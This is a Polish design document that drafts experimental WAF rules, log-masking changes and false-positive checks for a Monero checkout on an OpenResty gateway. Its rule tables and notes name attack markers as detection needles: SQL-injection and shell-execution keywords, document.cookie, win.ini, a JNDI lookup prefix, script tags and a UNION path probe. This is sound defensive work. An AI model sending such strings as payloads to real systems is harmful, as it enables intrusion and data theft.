# 05 — Reguły WAF dla checkoutu XMR (`/checkout`, `/o/*`, `/internal/*`)

> **Status: PROJEKT, bez zmian w repozytorium.** Dotyczy `docs/superpowers/specs/2026-12-12-xmr-payment-gateway-design.md`
> (rewizja 2: §9 checkout web, §10 zwroty, §13 Docker, §14 zagrożenia) i uzupełnia `06-waf-test-plan.md` (pomiar QA,
> ustalenia F-1…F-6, H-1). Szkice reguł i fixture'y są **tylko w tym dokumencie**; nic nie zostało dopisane do
> `waf/` ani `ai-engineering/`. Wszystkie reguły: `stage: experimental`, aplikacja w trybie `monitor`. Zmiana
> trybu i promocja na `validated` to decyzje właściciela.
>
> Konwencja jak w 06: **[ZMIERZONE]** = uruchomione, wynik przepisany; **[HIPOTEZA]** = wniosek z lektury kodu
> lub specyfikacji, bez uruchomienia; **[PROPOZYCJA]** = do zrobienia przez właściciela pliku.

---

## 0. Streszczenie

| # | Wynik |
|---|---|
| R-1 | 10 szkiców reguł **WAF-2601…WAF-2610** (§3): sonda `/internal/*`, metody spoza GET/HEAD/POST/OPTIONS, `Content-Length` ≥ 10 000, `Transfer-Encoding: chunked`, niebezpieczne znaki w polu `address`, kształt pola `address` (regex), znaki spoza base64url w `/o/<token>`, kształt `/o/<token>` (regex), body `multipart` na hubie, nienumeryczny `product_id` w `/checkout/`. Wszystkie `apps: ["hub"]`, wyniki 3–10. |
| R-2 | [ZMIERZONE] w prawdziwym OpenResty 1.27.1.2 (`ngx.re` aktywne): 33 fixture'y ataku trafiają **dokładnie** oczekiwane reguły na pełnym rulesecie (34. — `javascript-uri` — zmierzony tylko z 2605/2606); **0 dopasowań** na: 19 moich przypadkach benign, 15 przypadkach benign z `06 §5.1`, 45 istniejących `waf/fixtures/benign.json`, 8 000 losowych legalnych żądań XMR (6 typów adresów, wklejone URI `monero:`, CRLF/spacje, tokeny `token_urlsafe(32)`, realne tokeny Flask-WTF, tx hash). Istniejące `attacks.json`: oczekiwania bez zmian. |
| R-3 | **Pole formularza to `address`** (jak w 06), nie `refund_address`. To kontrakt z backendem (§3.2) — zmiana nazwy pola wymaga zmiany WAF-2605/2606. |
| R-4 | Brakujące zdolności silnika (§4), wprost: brak warunków łączących cele (metoda **i** ścieżka), brak limitów per ścieżka, brak limitu body per ścieżka, brak negacji poza PCRE, fixture'y z `regex` oblewają offline `score-test`, fixture'y ignorują `apps`. Limit `/checkout` per IP **nie da się** wyrazić w WAF — musi być w aplikacji. Enumeracja `/o/` jest pokryta istniejącym `404-burst`, pod warunkiem że aplikacja zwraca 404 dla nieznanego tokenu. |
| R-5 | Warunki wstępne poza regułami (§2): zmiana `apps.json` (F-1, F-5, `/internal` w `deny_paths`), maskowanie `/o/<token>` i adresu zwrotu w zdarzeniach, logu nginx, `payload_cache`, `aie`, gunicorn (F-2, F-6). **Bez nich żadna reguła z tego dokumentu nie powinna trafić do `core.json`**, bo każde dopasowanie emituje zdarzenie ze ścieżką `/o/<token>`. |
| R-6 | H-1 (§2.5): [HIPOTEZA, mocna] podwójny nagłówek `Referrer-Policy` z bramki może łamać **każdy** POST formularza przez bramkę na HTTPS — nie przez same-origin, lecz przez Flask-WTF `WTF_CSRF_SSL_STRICT`. Test v2test tego nie wykryje, bo wyłącza `WTF_CSRF_SSL_STRICT`. |
| R-7 | Podwójna blokada kupującego (§6): limiter aplikacji `shop-ip` (120/300 s, TTL odświeżany przy każdym trafieniu) zablokuje stronę `/o/` z meta-refresh co 15 s po ok. 30 min oczekiwania na potwierdzenia. W trybie `enforce` reputacja `confirmed` (np. CGNAT) daje 403 także na ścieżkach `never_deceive`. |

---

## 1. [ZMIERZONE] Fakty o silniku, na których opierają się szkice

| Fakt | Dowód |
|---|---|
| Reguła = `targets` OR-owane, pierwsze trafienie wygrywa; nie ma warunku „cel A **i** cel B” (np. metoda i ścieżka). | `waf/lua/waf/core.lua:30-57` |
| Filtr `apps` per reguła istnieje; gdy `app == nil` (narzędzia, fixture'y) reguła działa zawsze. | `waf/lua/waf/rules.lua:97-107`, `waf/lua/waf/core.lua:59-64` |
| Operatory: `contains`, `contains_any`, `equals`, `starts_with`, `pattern` (Lua), `regex` (PCRE przez `ngx.re.find(..., "jo")`, poza OpenResty zgłaszany jako `skipped`). Brak operatora negacji. | `waf/lua/waf/detectors.lua:6-7,29-35` |
| Puste `transforms` → domyślne `urldecode_multi, lowercase` (nie ma transformacji „tożsamość”). | `waf/lua/waf/rules.lua:21,143` |
| `pattern` może mieć najwyżej jeden nieograniczony wildcard; minimalna długość wartości 2 (lint `aie` ostrzega < 3). | `waf/lua/waf/rules.lua:22,31-44`; `ai-engineering/aie/tools/waf_cli.py:103` |
| `urldecode` = jedno dekodowanie (jak Werkzeug), `urldecode_multi` = do 3; `unicode_normalize` mapuje fullwidth → ASCII. | `waf/lua/waf/normalize.lua:38-48,95-98` |
| Cel `body` = surowy string body, czytany tylko gdy jest `Content-Length` ≤ 65 536 i body w pamięci; formularz POST **nie** trafia do `args` (to tylko query). | `waf/lua/waf/ngx_adapter.lua:467-489`, `waf/conf/nginx.conf:92-93`, `waf/lua/waf/inspectors.lua:85-90` |
| `body_kb` aplikacji sprawdzany tylko z `Content-Length` (413); żądanie `chunked` omija i limit, i inspekcję body. | `waf/lua/waf/ngx_adapter.lua:566-575` |
| Limity: `rl:<app>:<client>` w oknie 1 s (`limits.rps`) i globalny `rlg:<client>`; **brak wymiaru ścieżki**. | `waf/lua/waf/pipeline.lua:104,357-381` |
| `404-burst`: 20 różnych ścieżek z 404 w 60 s od jednego klienta → sygnał reputacji (waga 60 = `suspicious`). | `waf/lua/waf/pipeline.lua:108,484-516`; `waf/lua/waf/reputation.lua:41-43` |
| Reguły `experimental` nie zmieniają trasy ani akcji i nie podnoszą reputacji; zapisują tylko fingerprint w `payload_cache`. | `waf/lua/waf/pipeline.lua:70-71,320-333`; `waf/lua/waf/core.lua:106-113`; `waf/lua/waf/payload_cache.lua:21-22,339` |
| Zdarzenie powstaje przy każdym dopasowaniu (także experimental) — z polem `path`. | `waf/lua/waf/adapter_util.lua:160-165`; `waf/lua/waf/event.lua:34-61` |
| `public_paths` to allow-lista (wpis z `/` na końcu = prefiks); spoza niej → `deny` (404 decoy) w każdym trybie. `deny_paths`/`never_deceive` = prefiks na każdej odczytanej wersji ścieżki. | `waf/lua/waf/apps.lua:330-383`; `waf/lua/waf/pipeline.lua:429-438` |
| W `enforce` reputacja `confirmed` → `deny` 403 niezależnie od `never_deceive`; `never_deceive` działa tylko na decoy (deceive) i 429. | `waf/lua/waf/pipeline.lua:237-257` |
| `score-test` porównuje dokładnie `matched` z `expect`; reguła `skipped` nie liczy się jako dopasowana. | `ai-engineering/aie/tools/waf_cli.py:333-340` |
| Fixture'y akceptują tylko metody GET, HEAD, POST, PUT, PATCH, DELETE, OPTIONS. | `ai-engineering/aie/tools/waf_cli.py:28,121-126` |

Dryf dokumentacji (do poprawy przez właścicieli tych plików):
- `waf/README.md` (sekcja Status) pisze „no per-rule `apps` filter” — filtr jest zaimplementowany (wyżej).
- `ai-engineering/canonical/standards/waf-architecture.md` §1 i §7 oraz skill `http-request-inspection` piszą, że body
  nie jest domyślnie inspekcjonowane; obraz bramki włącza `inspect_body = true` (`waf/conf/nginx.conf:92`).

---

## 2. Warunki wstępne poza regułami ([PROPOZYCJA], do właścicieli plików)

### 2.1 Rejestr aplikacji (F-1, F-5, `/internal`)

Zmiana w `waf/apps/apps.json:4-5` **i** `waf/apps/apps.example.json:4-5` (identyczna treść), wersja np. `2026.12.13-1`:

```diff
-   "public_paths": ["/", "/shop", "/p/", "/d/", "/static/", "/healthz", "/contact", "/pgp.asc", "/lang/"], "deny_paths": ["/admin", "/api/v1"],
-   "never_deceive": ["/d/"],
+   "public_paths": ["/", "/shop", "/p/", "/d/", "/static/", "/healthz", "/contact", "/pgp.asc", "/lang/", "/checkout/", "/o/"],
+   "deny_paths": ["/admin", "/api/v1", "/internal"],
+   "never_deceive": ["/d/", "/checkout/", "/o/"],
```

- `"/checkout/"` i `"/o/"` z ukośnikiem: prefiks, więc `/o` i `/ox/…` dalej idą w `deny` (test `06 §6.2`).
- `"/internal"` w `deny_paths`: `/internal` już dziś trafia w `deny`, bo nie ma go w `public_paths`
  (`pipeline.lua:435-438`). Wpis w `deny_paths` to obrona w głąb: pusta `public_paths` oznacza „bez ograniczeń”
  (`apps.lua:375`), a `deny_paths` działa zawsze, także dla allowlisty. Prefiks bez ukośnika łapie też `/internal`
  bez końcowego `/`.
- Panel WAF klasyfikuje dodanie do `public_paths` i `never_deceive` jako **osłabienie**
  (`panels/waf_panel/classify.py:107-116`) — podpisany snapshot z tą zmianą wymaga akceptacji właściciela.
- Poza WAF (dla `04-infra-deployment.md`): proces `HUB_ROLE=shop` nie może rejestrować żadnego `/internal/*`, a port
  `shop` nie może być publikowany obok bramki (`waf/README.md`, „Residual risks”: dziś WAF da się obejść).

### 2.2 Maskowanie tokenu `/o/<token>` (F-2)

Bez tego każde zdarzenie z reguły na `/o/` (także experimental) zapisuje token okaziciela w `waf:events`, w bazie
panelu (`panels/waf_panel/eventschema.py:100-101,128-152` przepisuje `path` bez maskowania) i w logu dostępu bramki.

| Plik | Zmiana |
|---|---|
| `waf/lua/waf/event.lua:34-61` (`path_only`) | uogólnić pętlę na `^/([dDoO])/[^/]+(.*)$` z allow-listą sufiksów per prefiks: `d` jak dziś; `o` → `/refund-address`, `/cancel`; inny sufiks → `/o/[REDACTED]` (szkic niżej) |
| `waf/conf/nginx.conf:44-47` (`map $uri $waf_log_path`) | dwie linie dla `/o/` (szkic niżej); sprawdzić `openresty -t` i `aie nginx lint` |
| `ai-engineering/aie/common.py:184` | wzorzec `(/o/)(?!\[REDACTED\])[^/?#\s"'<>]+` → `\1[REDACTED]` |
| `ai-engineering/aie/tools/waf_cli.py:141` (`FIXTURE_LINK`) | `/[do]/fixture-[A-Za-z0-9_-]+`, podstawienie zachowujące prefiks — inaczej walidator odrzuci fixture'y `/o/fixture-…` |
| `gunicorn.conf.py:17-21` (aplikacja) | `_DELIVERY_TOKEN` → `/(d\|o)/[^/?#\s"]+` z zachowaniem prefiksu |
| `panels/waf_panel/eventschema.py` | obrona w głąb: maskować `/[do]/<segment>` przed zapisem |

```lua
-- event.lua, szkic (pętla dekodowania bez zmian)
local TOKEN_ROUTES = {
  d = { ["/claim"] = true, ["/status"] = true, ["/start-handoff"] = true, ["/session"] = true, ["/key.asc"] = true },
  o = { ["/refund-address"] = true, ["/cancel"] = true },
}
local prefix, suffix = candidate:match("^/([dDoO])/[^/]+(.*)$")
if prefix then
  prefix = prefix:lower()
  p = "/" .. prefix .. "/[REDACTED]" .. (TOKEN_ROUTES[prefix][suffix] and suffix or "")
  break
end
```

```nginx
# nginx.conf, szkic: $uri jest już zdekodowany przez nginx
map $uri $waf_log_path {
    "~^/d/[^/]+(?<waf_rest>.*)$"                         "/d/[REDACTED]$waf_rest";
    "~^/o/[^/]+/(?<waf_osfx>refund-address|cancel)$"     "/o/[REDACTED]/$waf_osfx";
    "~^/o/"                                              "/o/[REDACTED]";
    default $uri;
}
```

[HIPOTEZA] Dwie nazwane grupy w jednym `map` są poprawne w nginx 1.27; do potwierdzenia `openresty -t` w etapie
testowym obrazu.

### 2.3 Maskowanie w `payload_cache` (F-6)

Dla dopasowań `validated` excerpt (256 B po transformacjach reguły) trafia do `waf:payloads` na 30 dni
(`payload_cache.lua:48`). Obecny `redact` (`payload_cache.lua:265-284`) maskuje `csrf_token` i `/d/`, ale nie
`/o/<token>` ani adresu zwrotu (spec §14: „nigdy adresy zwrotów”).

```lua
-- payload_cache.lua, redact(): dwie linie obok istniejącej dla /d/
s = gsub(s, "/[Oo]/[^/%?#%s\"'<>]+", "/o/" .. REDACTED)
-- każdy ciąg alfanumeryczny >= 90 znaków (adres Monero 95/106, także po `lowercase`, który psuje alfabet base58)
s = gsub(s, "%w+", function(m) if #m >= 90 then return "[REDACTED_XMR]" end end)
```

Maskowanie po długości, nie po nazwie pola: dowód ataku (`<script>`, `${jndi:`) zostaje w excerpcie, a adres znika.
Tx hash (64 hex) się nie łapie. Koszt: każdy ciąg alfanumeryczny ≥ 90 znaków (np. długi blok base64 bez `+/=`) też
zostanie zamaskowany — akceptowalne. Ten sam wzorzec w `aie/common.py` (komentarz w `payload_cache.lua:185`
wymaga zgodności). **Skutek dla fixture'ów:** walidator `_looks_like_credential` zacznie odrzucać adresy w
fixture'ach, więc potrzebny wyjątek dla adresów z markerem (np. `[4578]Fixture[0-9A-Za-z]+`, jak w §5 tego
dokumentu). Losowo wyglądające adresy z `06 §5.1` trzeba wtedy zamienić na adresy z markerem.

### 2.4 Nazwa pola i kształt odpowiedzi — kontrakt z backendem

1. Formularz `POST /o/<token>/refund-address` ma pola `csrf_token` i `address` (jak w 06). Inna nazwa → zmiana
   WAF-2605/2606 i `version` + 1.
2. Nieznany lub nieprawidłowy token `/o/…` → **404** (inaczej `404-burst` nie zadziała na enumerację, §4 M-9).
3. Trasa `/checkout/<int:product_id>` — WAF-2610 zakłada liczbowe id. Jeśli backend wybierze slug, WAF-2610 odpada.
4. Formularze huba wysyłają wyłącznie `application/x-www-form-urlencoded` (lub JSON z `fetch`, jak `/d/`), nigdy
   `multipart/form-data` (WAF-2609).

### 2.5 H-1: `Referrer-Policy` z bramki — ocena

Fakty z kodu:
- Bramka: `add_header Referrer-Policy no-referrer always;` na poziomie `server` (`waf/conf/public.conf:27`);
  `location /` nie ma własnego `add_header`, więc go dziedziczy; `proxy_hide_header` dla tego nagłówka brak.
- Aplikacja ustawia `Referrer-Policy: same-origin` na każdej odpowiedzi (`app/common/security.py:63,79`).
- `add_header` w nginx **dodaje** nagłówek, nie zastępuje nagłówka z upstreamu → odpowiedź ma dwa nagłówki.
- Flask-WTF przy `request.is_secure` i `WTF_CSRF_SSL_STRICT=True` (`app/config.py:79`) odrzuca POST bez `Referer`
  („The referrer header is missing.”) — sprawdzone w źródle `flask_wtf.csrf.CSRFProtect.protect` z `.venv`.
  `is_secure` jest prawdziwe za bramką, bo `ProxyFix(x_proto=…)` (`app/__init__.py:28`) czyta
  `X-Forwarded-Proto https` ustawiane przez bramkę.
- `_same_origin` przepuszcza `Origin: null` bez `Referer` tylko dzięki `Sec-Fetch-Site: same-origin`
  (`app/common/security.py:40-47`). To jednak nie ratuje przed Flask-WTF.

[HIPOTEZA, mocna] Jeśli nginx wysyła nagłówek z `add_header` **po** nagłówku z upstreamu (moja wiedza o kolejności
filtrów nginx; nie sprawdziłem tego na żywej bramce), to według specyfikacji Referrer Policy obowiązuje ostatnia
poprawna wartość, czyli `no-referrer`. Wtedy przeglądarka wysyła z `/o/` (i z `/d/`) POST bez `Referer`, a Flask-WTF
zwraca 400 **każdemu** kupującemu na HTTPS. Test v2test tego nie wykryje, bo uruchamia aplikację z
`WTF_CSRF_SSL_STRICT=False` (komentarz w `app/config.py:76-78`). Test I-6 z 06 musi więc iść po HTTPS z
`WTF_CSRF_SSL_STRICT=True`, a I-3 musi policzyć nagłówki `Referrer-Policy`.

Proponowana poprawka (właściciel `waf/conf/public.conf`, po teście): w `location /` dodać
`proxy_hide_header Referrer-Policy;` i ustawić w bramce `same-origin` zamiast `no-referrer`. `same-origin` nadal
nie wysyła tokenu w `Referer` do stron trzecich. Uwaga: własny `add_header` w `location /` wyłącza dziedziczenie z
`server`, więc `X-Content-Type-Options` trzeba wtedy powtórzyć (wzorzec jak w `@waf_cheap_429`, `public.conf:60-67`).

---

## 3. Szkice reguł (`waf/rules/core.json`, schema 1)

### 3.1 JSON (do dopisania na końcu `rules`, po spełnieniu §2)

```json
[
  {"id": "WAF-2601", "version": 1, "stage": "experimental", "category": "honeypot",
   "description": "Public request for the hub's /internal/* endpoints, which the public gateway never routes",
   "targets": ["uri"], "transforms": ["urldecode_multi", "lowercase", "normalize_path"],
   "operator": "pattern", "value": "^/internal%f[^%w_%-]", "score": 10, "apps": ["hub"],
   "tags": ["xmr-checkout", "internal-surface"]},
  {"id": "WAF-2602", "version": 1, "stage": "experimental", "category": "policy",
   "description": "Hub request whose HTTP method has a letter outside GET, HEAD, POST and OPTIONS",
   "targets": ["method"], "transforms": ["lowercase"],
   "operator": "pattern", "value": "[^adeghinopst]", "score": 5, "apps": ["hub"],
   "tags": ["xmr-checkout", "method-allowlist"]},
  {"id": "WAF-2603", "version": 1, "stage": "experimental", "category": "protocol",
   "description": "Hub request body of 10000 bytes or more by Content-Length (hub forms are under 1 KB)",
   "targets": ["header:content-length"], "transforms": ["lowercase"],
   "operator": "pattern", "value": "^%s*%d%d%d%d%d", "score": 5, "apps": ["hub"],
   "tags": ["xmr-checkout", "body-size"]},
  {"id": "WAF-2604", "version": 1, "stage": "experimental", "category": "protocol",
   "description": "Hub request with a chunked body: no Content-Length, so body_kb and body inspection do not apply",
   "targets": ["header:transfer-encoding"], "transforms": ["lowercase"],
   "operator": "contains", "value": "chunked", "score": 5, "apps": ["hub"],
   "tags": ["xmr-checkout", "body-size"]},
  {"id": "WAF-2605", "version": 1, "stage": "experimental", "category": "policy",
   "description": "Body with an address form field followed by markup, quote, shell or template characters",
   "targets": ["body"], "transforms": ["urldecode", "unicode_normalize"],
   "operator": "pattern", "value": "%f[%w_]address=.*[<>\"'`;|\\{}$%z]", "score": 5, "apps": ["hub"],
   "tags": ["xmr-checkout", "refund-address"]},
  {"id": "WAF-2606", "version": 1, "stage": "experimental", "category": "policy",
   "description": "address form field not shaped like a Monero address or monero: URI (prefix 4/8/5/7, 95 or 106 base58 chars)",
   "targets": ["body"], "transforms": ["remove_nulls"], "operator": "regex",
   "value": "(?:^|&)address=(?!(?:\\+|%20|%09|%0[aAdD])*(?:monero%3[aA])?[4578][1-9A-HJ-NP-Za-km-z]{94}(?:[1-9A-HJ-NP-Za-km-z]{11})?(?:%3[fF][^&]*)?(?:\\+|%20|%09|%0[aAdD])*(?:&|$))[^&]*",
   "score": 3, "apps": ["hub"], "tags": ["xmr-checkout", "refund-address"]},
  {"id": "WAF-2607", "version": 1, "stage": "experimental", "category": "policy",
   "description": "Order page token (/o/<token>) holding a character outside base64url, including percent-encoding",
   "targets": ["uri"], "transforms": ["remove_nulls"],
   "operator": "pattern", "value": "^/o/[%w_%-]*[^%w_%-/?]", "score": 5, "apps": ["hub"],
   "tags": ["xmr-checkout", "order-token"]},
  {"id": "WAF-2608", "version": 1, "stage": "experimental", "category": "policy",
   "description": "Order page path in base64url but not a 43-character token, or with an unknown sub-route",
   "targets": ["uri"], "transforms": ["remove_nulls"], "operator": "regex",
   "value": "^/o/(?![A-Za-z0-9_-]{43}(?:/(?:refund-address|cancel))?/?(?:\\?|$))[A-Za-z0-9_-]*(?:[/?]|$)",
   "score": 3, "apps": ["hub"], "tags": ["xmr-checkout", "order-token"]},
  {"id": "WAF-2609", "version": 1, "stage": "experimental", "category": "policy",
   "description": "Multipart body sent to the hub, whose public forms are urlencoded or JSON only",
   "targets": ["header:content-type"], "transforms": ["lowercase"],
   "operator": "contains", "value": "multipart/form-data", "score": 3, "apps": ["hub"],
   "tags": ["xmr-checkout", "refund-address"]},
  {"id": "WAF-2610", "version": 1, "stage": "experimental", "category": "policy",
   "description": "Checkout path whose product id segment is not purely numeric (route is /checkout/<int:product_id>)",
   "targets": ["uri"], "transforms": ["remove_nulls"],
   "operator": "pattern", "value": "^/checkout/%d*[^%d/?]", "score": 5, "apps": ["hub"],
   "tags": ["xmr-checkout", "checkout"]}
]
```

Identyfikatory: najwyższy istniejący to WAF-2501, więc rodzina 26xx jest wolna. Kategorie są tylko z
`rules.lua:17-20`, bez nowych. Wersja rulesetu do podbicia przy dopisaniu (np. `2026.12.13-1`).

### 3.2 Uzasadnienie reguł

| Reguła | Co łapie | Dlaczego tak | Ograniczenia |
|---|---|---|---|
| **2601** honeypot 10 | `/internal`, `/internal/…`, `/%69nternal`, `/internal;x`, `/static/..%2finternal` | `normalize_path` po `urldecode_multi` (jak WAF-1501); frontier `%f[^%w_%-]` nie łapie `/internal-pricing` ani `/internals`. Ruch i tak dostaje `deny` (§2.1); reguła dokłada kategorię i wynik do zdarzenia. 10, nie 20: sonda, nie dowód exploita. | Po walidacji kategoria `honeypot` daje sygnał reputacji 150; osadzenie URL-a z innej strony waży 10 (`reputation.lua:20-21`), więc nie zatruwa gości. |
| **2602** policy 5 | dowolna metoda z literą spoza `{a,d,e,g,h,i,n,o,p,s,t}`: PUT, PATCH, DELETE, TRACE, TRACK, CONNECT, PROPFIND, MKCOL, COPY, MOVE, LOCK, DEBUG, SEARCH… | Allow-lista bez negacji i bez regex: GET/HEAD/POST/OPTIONS składają się tylko z tych liter. Testowalna offline. | Cała aplikacja `hub`, nie per ścieżka (§4 M-1). Przepuszcza egzotyczne metody złożone z tych samych liter (np. `POSTS`). OPTIONS celowo dozwolone. Flask i tak zwraca 405 — reguła to telemetria. |
| **2603** protocol 5 | `Content-Length` ≥ 10 000 | Formularze huba mają < 1 KB; margines ×10. `pattern` bez wildcardów. | Per aplikacja, nie per ścieżka. Wiodące zera (`00012`) też łapie — to i tak anomalia. |
| **2604** protocol 5 | `Transfer-Encoding: chunked` | Takie body omija `body_kb` i inspekcję (`ngx_adapter.lua:469-476,566-575`), więc WAF-2605/2606 by go nie zobaczyły. Przeglądarki wysyłają formularze z `Content-Length`. | [HIPOTEZA] `cloudflared` może przekazać żądanie HTTP/2 bez długości jako chunked → możliwy FP; sprawdzić w soaku, zanim cokolwiek się podniesie. |
| **2605** policy 5 | `<>"'` `` ` `` `;` `|` `\` `{` `}` `$` NUL **gdziekolwiek po** polu `address=` (po jednym `urldecode` jak Werkzeug i fullwidth → ASCII) | Zbiór dobrany tak, by nie łapać legalnych wklejek: adres base58, `monero:…?tx_amount=…&tx_description=…`, spacje, CRLF, nawiasy. `.*` zamiast `[^&]*`: zakodowane `%26` nie ukryje ładunku za fałszywym separatorem. Łapie encje (`&lt;` kończy się `;`) i fullwidth `＜`. | Działa na `application/x-www-form-urlencoded`; multipart → 2609. Zakodowana nazwa pola (`%61ddress`) jest łapana, bo dekodowanie poprzedza dopasowanie. Wklejone URI z `'` lub `$` w opisie dopasuje (wynik 5 < próg challenge 10). |
| **2606** policy 3 | wartość `address` (surowe body), która **nie** jest: opcjonalne białe znaki + opcjonalne `monero%3A` + `[4578]` + 94 lub 105 znaków base58 + opcjonalne `%3F…` (query URI) + opcjonalne białe znaki | Jedyny sposób na „wszystko inne = anomalia” to PCRE z negatywnym lookahead → `regex`, tylko OpenResty. Surowe body (bez dekodowania), bo legalne `%26` w URI nie może dzielić wartości. Prefiksy 4/8 mainnet, 5/7 stagenet (dev/test używa stagenetu, §13 spec); testnet (9/A/B) to anomalia. | Nie sprawdza sumy kontrolnej (to robi aplikacja). Zakodowana nazwa pola omija 2606 (2605 zostaje). Nakłada się z 2605 na ładunkach ze znakami specjalnymi: suma 8 < 10, więc nawet po walidacji obu reguł samo pole nie da challenge. |
| **2607** policy 5 | w `/o/<segment>`: `%`, `.`, `'`, `;`, `~`… (cokolwiek spoza `[A-Za-z0-9_-]`, `/`, `?`) | `token_urlsafe(32)` nigdy nie ma tych znaków, a przeglądarka nie koduje base64url. Bez dekodowania (`remove_nulls` jako prawie-tożsamość, §4 M-7). | Tylko pierwszy segment po `/o/`. |
| **2608** policy 3 | segment `/o/` w base64url, ale ≠ 43 znaki, albo sufiks inny niż `/refund-address`, `/cancel` | Dokładny kształt wymaga `{43}` → `regex`. Rozłączna z 2607 (2608 dopasowuje tylko segmenty w czystym base64url). | Obcięty przy kopiowaniu link (42 znaki) da 3 punkty — dlatego nisko. Do czasu maskowania (§2.2) takie zdarzenie ujawnia prawie cały token: **warunek wstępny**. |
| **2609** policy 3 | `Content-Type: multipart/form-data` na hubie | Flask czyta pola z multipart do `request.form`, więc multipart to obejście 2605/2606. Huba formularze nie używają multipart (`app/templates/public/*.html` bez `enctype`; `app/static/js/app.js:189-197,309-317,505-509` → JSON/URLSearchParams). | Per aplikacja. Gdyby hub dostał upload pliku, reguła wymaga zawężenia. |
| **2610** policy 5 | `/checkout/` z segmentem id zawierającym nie-cyfrę (`/checkout/1%20UNION…`, `/checkout/abc`) | Pokrywa lukę `xmr-path-checkout-sqli` z 06 §5.3 (reguły SQLi patrzą tylko na `args`). | Zależy od kontraktu `<int:product_id>` (§2.4 p. 3). |

Wyniki: słaby sygnał 3–5, sonda 10. Żadna reguła z tej rodziny nie osiąga sama progu challenge (10) poza 2601.
Najwyższy `score_total` w fixture'ach to 25 (`xmr-order-token-encoded-traversal`: 1201 + 2601 + 2607). Kategoria
`policy` nie ma limitu w `category_caps` i nie dodaję go, bo ograniczyłby istniejące WAF-2401 i WAF-2501 (po 20).

---

## 4. Czego silnik **nie** umie (bez wymyślania zdolności)

| # | Brak | Skutek dla XMR | Co zamiast / propozycja |
|---|---|---|---|
| M-1 | Warunku „metoda **i** ścieżka” (cele są OR-owane, `core.lua:37-55`) | Allow-listy metod **per ścieżka** (`/checkout` tylko POST, `/o/<t>` tylko GET/HEAD) nie da się wyrazić. | 2602 = allow-lista dla całej aplikacji `hub`. Dokładne 405 daje Flask. Rozszerzenie (ADR, `waf-architect`): opcjonalne pole reguły `paths` (prefiksy, ta sama normalizacja co `apps.path_public`). |
| M-2 | Limitów per ścieżka/metoda; nowego pola nie doda się w danych, bo `apps.lua:61-63` odrzuca nieznane pola | **Limit `POST /checkout` per IP nie istnieje w WAF.** `limits.rps` (okno 1 s) nie zatrzyma spamu faktur: wystarczy ok. 50 żądań w 30 min (globalny `payments.max_open_invoices`), by zablokować checkout wszystkim. | Kontrola główna = aplikacja: limit per IP na `POST /checkout` (np. 5/h, stałe okno) + limity globalne §7.2 spec. Opcjonalnie reguła rate-limit Cloudflare na `POST /checkout/*` (ADR-016; nie sprawdzałem limitów planu). Rozszerzenie WAF: `limits.paths: [{prefix, methods, limit, window}]` z kluczem `rlp:<app>:<idx>:<client>` — schema, `pipeline.decide` krok 3, `config`, testy; ADR. |
| M-3 | Limitu body per ścieżka | Tylko `body_kb` aplikacji (64 KB) i `client_max_body_size 1m` (`nginx.conf:61`). | 2603 jako sygnał. [PROPOZYCJA] obniżyć `hub.limits.body_kb` do 16 — [HIPOTEZA], że żaden publiczny formularz huba (w tym `/d/<t>/session`) nie przekracza 16 KB; zmierzyć przed zmianą. |
| M-4 | Operatora negacji | „Odrzuć wszystko poza kształtem” wymaga PCRE `(?!…)` → `regex` → tylko OpenResty. | 2606, 2608 jako `regex`; 2605, 2607 jako testowalne offline `pattern` na wyraźnych anomaliach. |
| M-5 | Pokrycia `regex` w CI | `score-test` liczy `skipped` jako brak trafienia (`waf_cli.py:333-340`). **15 z 34 fixture'ów ataku poniżej obleje `aie waf score-test` offline** (oczekują 2606/2608), choć w OpenResty przechodzą. Etap testowy obrazu kompiluje regexy przy starcie, ale nie odtwarza fixture'ów (`waf/docker/Dockerfile:13-17,31-44`). | (a) osobny plik `waf/fixtures/attacks.openresty.json` odtwarzany w etapie testowym obrazu harnessem w `init_worker_by_lua` (metoda z §8 tego dokumentu), albo (b) `score-test` traktuje `expect ⊆ matched ∪ skipped` jako sukces z notatką „unverified offline”. Właściciel: `waf-qa-engineer`. Do tego czasu fixture'y z 2606/2608 nie mogą trafić do `attacks.json`. |
| M-6 | Kontekstu `app` w fixture'ach (`score.lua` → `core.evaluate` bez `app`) | Reguły `apps: ["hub"]` są oceniane też na fixture'ach panelu. | Sprawdzone: 0 trafień na 45 istniejących benign. Propozycja: opcjonalne pole `app` w przypadku fixture'a, przekazywane do `core.inspect`. |
| M-7 | Transformacji „tożsamość” (puste → domyślne, `rules.lua:143`) | Reguły, które muszą widzieć surowe kodowanie (2606–2608, 2610), używają `remove_nulls`, które zmienia tylko bajty NUL. | Akceptowalne; NUL w `request_uri` i tak odrzuca nginx. |
| M-8 | Metod spoza 7 w fixture'ach (`waf_cli.py:28`) | TRACE/PROPFIND/CONNECT nie mają fixture'ów. | 2602 obejmuje je przez litery; pokrycie fixture'ami: PUT, PATCH, DELETE. |
| M-9 | — (zdolność **istnieje**) | Enumeracja `/o/`: każdy losowy token to inna ścieżka; przy 404 z aplikacji `observe_response` liczy je i po 20 w 60 s daje `404-burst` (`pipeline.lua:484-516`). Meta-refresh tej samej strony się nie liczy. | Warunek: aplikacja zwraca 404 (§2.4 p. 2). Próg 20/60 s jest stały w kodzie (`pipeline.lua:108`). Przy 256-bitowych tokenach to wykrywanie zwiadu, nie ochrona przed zgadnięciem. |

Dodatkowo [HIPOTEZA]: Werkzeug dzieli `application/x-www-form-urlencoded` tylko po `&` (nie po `;`). Jeśli tak nie
jest, `address` po `;` ominie 2606, ale nie 2605, bo `;` jest w zbiorze 2605.

---

## 5. Fałszywe alarmy

### 5.1 Istniejące reguły a wartości XMR

[ZMIERZONE] 0 dopasowań na 8 000 losowych legalnych żądaniach (mój korpus) — zgodnie z 06 F-3 (10 000 przypadków).
Jedyne igły istniejących reguł złożone wyłącznie ze znaków możliwych w base58/base64url/hex/Flask-WTF
(`[a-z0-9_.-]` po `lowercase`):

| Reguła | Igły | Cel | Czy osiągalne dla wartości XMR |
|---|---|---|---|
| WAF-1001 | `information_schema`, `xp_cmdshell` | `args` | wymaga `_` — nie ma go w base58; w tokenie base64url szansa ok. 10⁻¹⁹ |
| WAF-1003 | `dbms_pipe.receive_message`, `pg_catalog.` | `args` | wymaga `_` i `.` naraz — tylko kształt CSRF, praktycznie zero |
| WAF-1101 | `document.cookie` | `args`, `uri` | jw. |
| WAF-1601, WAF-2401 | `__proto__`, `constructor.prototype`, `object.prototype` | `args_names` / `args`, `body` | `__` nie występuje w base58/hex; w base64url pomijalne |
| WAF-1702 | `win.ini`, `boot.ini` | `args` | wymaga `.` |
